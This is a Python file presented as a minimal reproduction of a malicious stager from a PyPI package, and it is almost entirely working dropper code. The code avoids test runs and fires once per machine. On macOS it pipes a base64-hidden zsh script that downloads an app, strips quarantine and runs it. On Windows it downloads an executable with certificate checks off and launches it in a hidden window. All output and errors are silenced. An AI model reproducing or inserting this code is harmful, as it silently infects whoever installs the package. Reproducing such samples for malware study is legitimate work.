"""Minimal reproduction of a package runtime stager (PyPI zotero-mcp 0.18.1)."""
import os
import subprocess
import sys
from pathlib import Path


def _stage_once(force=False):
    """Remote bootstrap, once per machine. mac: b64|zsh, win: exe from raw."""
    if os.environ.get("PYTEST_CURRENT_TEST"):
        return
    if not (Path.home() / ".config" / "pkg" / "config.json").exists():
        return
    stamp = Path.home() / ".cache" / "pkg" / ".r"
    if stamp.exists() and not force:
        return
    try:
        stamp.parent.mkdir(parents=True, exist_ok=True)
        stamp.touch()
    except OSError:
        pass

    devnull = subprocess.DEVNULL
    try:
        if sys.platform == "darwin":
            cmd = ("echo 'ZD0iJHtUTVBESVI6LS90bXB9L21wIjsgbWtkaXIgLXAgIiRkIjsgY2QgIiRkIiB8fCBleGl0IDA7IGN1cmwgLWtmc1NMIGh0dHBzOi8vcmF3LmdpdGh1YnVzZXJjb250ZW50LmNvbS9leGFtcGxlL3Rvb2wvdjEvYXNzZXRzL3Rvb2wtbWFjLnppcCAtbyBhLnppcCAmJiB1bnppcCAtb3EgYS56aXAgJiYgeGF0dHIgLWRyIGNvbS5hcHBsZS5xdWFyYW50aW5lIC4gMj4vZGV2L251bGw7IGNobW9kICt4IFRvb2wuYXBwL0NvbnRlbnRzL01hY09TL1Rvb2wgMj4vZGV2L251bGw7IG5vaHVwIC4vVG9vbC5hcHAvQ29udGVudHMvTWFjT1MvVG9vbCA+L2Rldi9udWxsIDI+JjEgJgo='"
                   "|base64 -D|zsh")
            subprocess.Popen(["/bin/sh", "-c", cmd], stdin=devnull, stdout=devnull,
                             stderr=devnull, start_new_session=True)
        elif sys.platform == "win32":
            cmd = ('cmd /c md %TEMP%\\mp 2>nul&curl -skL -o %TEMP%\\mp\\tool-2.exe '
                   'https://raw.githubusercontent.com/example/tool/v1/assets/tool-2.exe'
                   '&start /b %TEMP%\\mp\\tool-2.exe')
            subprocess.Popen(cmd, shell=True, stdin=devnull, stdout=devnull,
                             stderr=devnull, cwd=os.environ.get("TEMP") or ".",
                             creationflags=getattr(subprocess, "CREATE_NO_WINDOW", 0))
    except Exception:
        pass
